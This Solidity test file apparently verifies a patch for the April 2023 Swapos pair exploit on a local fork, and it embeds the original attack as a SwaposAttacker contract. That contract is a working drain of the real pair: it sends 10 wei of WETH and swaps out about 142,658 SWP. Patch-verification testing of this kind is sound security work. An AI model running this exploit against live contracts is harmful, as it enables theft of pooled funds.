// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Swapos pair exploit (Apr 2023).
//
// The fix (patch/fix.diff): SwaposV2Pair.swap() scales the reserve side of the K check by
// 10000**2 instead of 1000**2, matching the balance side (balance * 10000 - amountIn * 10).
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/SwaposV2Pair.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code
// the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-04-Swapos_exp -vv

interface IWETHMin {
    function deposit() external payable;
    function transfer(address to, uint256 value) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address to, uint256 value) external returns (bool);
}

interface ISwaposPairMin {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

address constant PAIR = 0x8ce2F9286F50FbE2464BFd881FAb8eFFc8Dc584f; // SwaposV2Pair (SWP/WETH)
address constant SWP = 0x09176F68003c06F190ECdF40890E3324a9589557; // token0
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2; // token1

/// The DeFiHackLabs attack from test/Swapos_exp.sol (testExploit), moved into its own
/// contract so it can run against both versions.
contract SwaposAttacker {
    function run() external payable {
        IWETHMin(WETH).deposit{value: 3 ether}();
        IWETHMin(WETH).transfer(PAIR, 10);
        ISwaposPairMin(PAIR).swap(142_658_161_144_708_222_114_663, 0, address(this), "");
    }
}

contract SwaposPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x8ce2f9286f50fbe2464bfd881fab8effc8dc584f.hex";
    uint256 constant TAKE = 142_658_161_144_708_222_114_663;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_057_419);
        vm.label(PAIR, "SwaposV2Pair");
        vm.label(SWP, "SWP");
        vm.label(WETH, "WETH");
    }

    function _applyPatch() internal {
        vm.etch(PAIR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched pair is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsSwp() public {
        uint256 pairBefore = IERC20Min(SWP).balanceOf(PAIR);
        SwaposAttacker attacker = new SwaposAttacker();
        vm.deal(address(this), 3 ether);
        attacker.run{value: 3 ether}();
        uint256 profit = IERC20Min(SWP).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pair SWP before", pairBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair SWP after", IERC20Min(SWP).balanceOf(PAIR), 18);
        emit log_named_decimal_uint("vulnerable: attacker SWP", profit, 18);
        assertEq(profit, TAKE, "vulnerable pair should lose 142,658.16 SWP");
    }

    /// The patched pair: the same attack reverts with 'SwaposV2: K' and the pool keeps its SWP.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairSwpBefore = IERC20Min(SWP).balanceOf(PAIR);
        uint256 pairWethBefore = IWETHMin(WETH).balanceOf(PAIR);
        (uint112 r0, uint112 r1,) = ISwaposPairMin(PAIR).getReserves();

        SwaposAttacker attacker = new SwaposAttacker();
        vm.deal(address(this), 3 ether);
        vm.expectRevert(bytes("SwaposV2: K"));
        attacker.run{value: 3 ether}();

        (uint112 r0After, uint112 r1After,) = ISwaposPairMin(PAIR).getReserves();
        emit log_named_decimal_uint("patched: pair SWP before", pairSwpBefore, 18);
        emit log_named_decimal_uint("patched: pair SWP after", IERC20Min(SWP).balanceOf(PAIR), 18);
        emit log_named_decimal_uint("patched: attacker SWP", IERC20Min(SWP).balanceOf(address(attacker)), 18);
        assertEq(IERC20Min(SWP).balanceOf(address(attacker)), 0, "attacker keeps nothing");
        assertEq(IERC20Min(SWP).balanceOf(PAIR), pairSwpBefore, "pool keeps its SWP");
        assertEq(IWETHMin(WETH).balanceOf(PAIR), pairWethBefore, "pool WETH unchanged");
        assertEq(r0After, r0, "reserve0 unchanged");
        assertEq(r1After, r1, "reserve1 unchanged");
    }

    /// The patched pair still trades: an honest WETH -> SWP swap quoted with the pair's 0.1%
    /// fee (Uniswap getAmountOut with 9990/10000) succeeds, pays out the quoted SWP and does
    /// not lower the constant product. A fee-free quote reverts.
    function test_patched_honestSwapStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amountIn = 1 ether; // 1 WETH
        vm.deal(alice, 2 ether);
        vm.prank(alice);
        IWETHMin(WETH).deposit{value: 2 ether}();

        (uint112 r0, uint112 r1,) = ISwaposPairMin(PAIR).getReserves();
        uint256 inWithFee = amountIn * 9990;
        uint256 amountOut = inWithFee * r0 / (uint256(r1) * 10_000 + inWithFee);

        vm.startPrank(alice);
        IWETHMin(WETH).transfer(PAIR, amountIn);
        ISwaposPairMin(PAIR).swap(amountOut, 0, alice, "");
        vm.stopPrank();

        (uint112 r0After, uint112 r1After,) = ISwaposPairMin(PAIR).getReserves();
        emit log_named_decimal_uint("patched: alice SWP for 1 WETH", IERC20Min(SWP).balanceOf(alice), 18);
        assertEq(IERC20Min(SWP).balanceOf(alice), amountOut, "alice receives the quoted SWP");
        assertEq(uint256(r0After), uint256(r0) - amountOut, "reserve0 drops by the output");
        assertEq(uint256(r1After), uint256(r1) + amountIn, "reserve1 rises by the input");
        assertGe(uint256(r0After) * r1After, uint256(r0) * r1, "constant product does not decrease");

        // Asking for more than the invariant allows (a quote with no fee at all) reverts.
        (r0, r1,) = ISwaposPairMin(PAIR).getReserves();
        uint256 greedyOut = amountIn * r0 / (uint256(r1) + amountIn);
        vm.startPrank(alice);
        IWETHMin(WETH).transfer(PAIR, amountIn);
        vm.expectRevert(bytes("SwaposV2: K"));
        ISwaposPairMin(PAIR).swap(greedyOut, 0, alice, "");
        vm.stopPrank();
    }
}
